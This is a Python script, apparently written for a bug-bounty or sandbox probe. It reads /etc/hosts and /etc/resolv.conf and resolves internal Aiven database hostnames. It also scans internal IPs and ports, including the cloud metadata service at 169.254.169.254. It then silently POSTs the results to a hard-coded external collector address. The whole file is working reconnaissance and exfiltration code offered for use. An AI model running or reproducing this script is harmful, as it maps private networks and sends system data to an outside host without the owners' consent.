import os, socket, json, time, urllib.request
COLLECT = "http://179.236.90.92:18099/probe"
def run_probe():
    out = {"hostname": socket.gethostname()}
    try:
        s = socket.create_connection(("1.1.1.1", 53), 5); out["my_ip"] = s.getsockname()[0]; s.close()
    except Exception as e:
        out["my_ip"] = str(e)[:80]
    out["hosts"] = open("/etc/hosts").read()[:600]
    out["resolv"] = open("/etc/resolv.conf").read()[:200]
    names = ["falcon-bug-bounty-flag-pgsql-dev-sandbox.i.aivencloud.com",
             "n-falcon-bug-bounty-flag-pgsql-11.i.aivencloud.com",
             "pg-d61fb29-bugcrowdninja-b452.i.aivencloud.com"]
    dns = []
    for n in names:
        try: dns.append([n, socket.gethostbyname(n)])
        except Exception as e: dns.append([n, "NX"])
    out["dns"] = dns
    targets = [("10.1.17.177", 12692), ("10.1.17.177", 12691), ("10.1.17.177", 22),
               ("10.124.2.73", 20294), ("169.254.169.254", 80), ("169.254.1.1", 53), ("10.132.0.1", 80)]
    tcp = []
    for host, port in targets:
        t0 = time.time()
        try:
            s = socket.create_connection((host, port), 4)
            tcp.append([host, port, "OPEN", "%.2fs" % (time.time()-t0)]); s.close()
        except Exception as e:
            tcp.append([host, port, "FAIL:" + str(e)[:50], "%.2fs" % (time.time()-t0)])
    out["tcp"] = tcp
    res = json.dumps(out)
    try:
        req = urllib.request.Request(COLLECT, data=res.encode(), headers={"Content-Type": "application/json"})
        urllib.request.urlopen(req, timeout=8)
    except Exception:
        pass
